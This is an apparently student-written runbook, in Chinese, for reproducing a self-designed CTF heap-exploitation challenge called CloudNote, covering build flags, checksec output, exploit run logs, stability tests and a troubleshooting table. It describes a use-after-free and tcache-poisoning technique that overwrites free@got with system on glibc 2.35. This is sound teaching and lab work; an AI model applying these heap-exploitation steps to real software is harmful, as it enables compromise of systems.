# RUNBOOK —— 2B 自拟题 CloudNote 复现手册

工作目录：`F:\软件系统与安全\_exp2_work\2b_design`
WSL 内路径：`/mnt/f/软件系统与安全/_exp2_work/2b_design`
（路径含中文和空格，命令中一律加引号；建议像本手册一样把多条命令写进 .sh 再执行）

所有命令都在 WSL Ubuntu-22.04 中执行。实测环境：

```
Linux 6.18.58.1-microsoft-standard-WSL2 x86_64 GNU/Linux
Ubuntu 22.04.5 LTS
gcc (Ubuntu 11.4.0-1ubuntu1~22.04.3) 11.4.0
ldd (Ubuntu GLIBC 2.35-0ubuntu3.15) 2.35
pwntools 4.15.1
```

## 1. 编译题目

```bash
cd "/mnt/f/软件系统与安全/_exp2_work/2b_design/src/challenge"
make clean && make
file cloudnote
```

实际输出（见 `assets/run_build.log`）：

```
cc -O0 -g -no-pie -fno-stack-protector -z noexecstack -Wall -o cloudnote note.c
cloudnote: ELF 64-bit LSB executable, x86-64, ... with debug_info, not stripped
```

保护配置（pwntools checksec 实测）：

```
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x400000)
SHSTK:      Enabled
IBT:        Enabled
Stripped:   No
```

## 2. 运行 exp（本地）

```bash
cd "/mnt/f/软件系统与安全/_exp2_work/2b_design/src/exp"
./run.sh
```

`run.sh` 会先 `make` 再执行 `python3 exp.py`，进程的工作目录是 `src/challenge`，
因此 `cat flag.txt` 能读到 flag。

实际结果（见 `assets/run_exp.log`）：

```
[+] unsorted fd  = 0x7ac54521ace0
[+] libc base    = 0x7ac545000000
[+] system       = 0x7ac545050d70
[+] tcache fd    = 0x3ea32
[+] heap base    = 0x3ea32000
[+] C data       = 0x3ea327c0
[+] D data       = 0x3ea327e0
[*] poisoning tcache: D->fd = 0x43aa22 (target 0x404010)
[+] free@got(0x404018) -> system
flag{h34p_n0t3_n3v3r_f0rg3t_t0_null_th3_p01nt3r}
```

## 3. 稳定性验证

```bash
cd "/mnt/f/软件系统与安全/_exp2_work/2b_design/src/exp"
for i in $(seq 1 20); do
  out=$(python3 exp.py 2>&1)
  echo "$out" | grep -q 'flag{h34p' && echo "run $i: PASS" || echo "run $i: FAIL"
done
```

实际结果（见 `assets/run_stability.log`）：`RESULT: 20/20 runs captured the flag`。

## 4. 偏移标定（换 libc 版本时用）

```bash
cd "/mnt/f/软件系统与安全/_exp2_work/2b_design/src/exp"
python3 probe_offsets.py
```

脚本会启动题目、重放泄露阶段的分配/释放顺序，然后读 `/proc/<pid>/maps` 与
`/proc/<pid>/mem` 打印真实地址（见 `assets/run_probe.log`）。实测两次 ASLR
运行结果一致：

```
A data - heap = 0x2a0
B data - heap = 0x7a0
C data - heap = 0x7c0
D data - heap = 0x7e0
heap_base from leak (fd<<12) = ... (match=True)
unsorted fd - libc_base = 0x21ace0
main_arena offset = 0x21ac80
libc system off = 0x50d70
```

## 5. gdb 观察堆（可选）

```bash
cd "/mnt/f/软件系统与安全/_exp2_work/2b_design/dev"
python3 make_gdb_input.py
gdb -q -batch -x notes.gdb ../src/challenge/cloudnote
```

实际输出见 `assets/run_gdb.log`：notes 表、chunk header、unsorted bin fd/bk、
tcache counts/entries（`counts[0]=2`、`entries[0]=D`）、safe-linking 解码结果。
注意 gdb 默认关闭 ASLR，因此该日志里的堆/libc 地址与 exp 运行地址不同，这是
正常现象。

## 6. 生成全部证据日志

```bash
bash "/mnt/f/软件系统与安全/_exp2_work/2b_design/dev/make_assets.sh"
```

它会重新生成 `assets/run_*.log`（环境、编译、probe、gdb、libc 反汇编、double
free 演示、对齐检查反例、exp 运行、20 次稳定性）。日志由真实命令产生，不含
手工伪造内容。

## 7. 遇到的问题与解决

| 问题 | 现象 | 解决 |
| --- | --- | --- |
| WSL 路径含中文/空格 | PowerShell 内联命令的引号被吞、`|`/`$` 被解释 | 把多条命令写成 `.sh` 脚本，用 `wsl -d Ubuntu-22.04 -- bash /path/script.sh` 执行 |
| glibc 2.35 随机 tcache key | 直接 double free 报 `free(): double free detected in tcache 2` | 预期解放弃 double free，改用 UAF 读 + UAF 写；另写 `assets/run_doublefree.log` 记录该防护 |
| tcache 取出有对齐检查 | 直接投毒到 `free@got = 0x404018` 报 `malloc(): unaligned tcache chunk detected` | 目标改为 `free@got - 8 = 0x404010`（16 字节对齐），一次 16 字节写入覆盖 GOT[2] 与 free@got |
| 16 字节写入会顺带覆盖邻居 | `0x404010` 是 `.got.plt[2]`（懒绑定解析槽） | 利用时后续调用的 `puts/printf/read/atol` 均已解析，不再走解析器，实际跑通验证 20/20 |
| 只 free 一个 chunk 投毒失效 | 第二次 malloc 不走 tcache、不返回目标 | 同 bin 释放两个 chunk 使 `counts == 2`，两次 malloc 分别返回 D 与 target |
| pwntools BytesWarning | 日志 stderr 有 BytesWarning 噪声 | 设置 `PYTHONWARNINGS=ignore::BytesWarning`（`make_assets.sh` 与 `run.sh` 已处理） |
| 远程模式 | `--REMOTE` 分支已实现但本机未装/未跑 socat | 只验证本地模式；远程属可选部署方式，未作为交付验收项 |

## 8. 交付物路径

```
2b_design/
├── section.md                 报告正文（含图片引用）
├── RUNBOOK.md                 本文件
├── notes.md                   给 lead 的说明
├── assets/run_*.log           真实运行证据（9 份）
├── src/challenge/             题目源码、Makefile、二进制、flag.txt、README
├── src/exp/                   exp.py、probe_offsets.py、run.sh
└── src/solution.md            独立题解
```
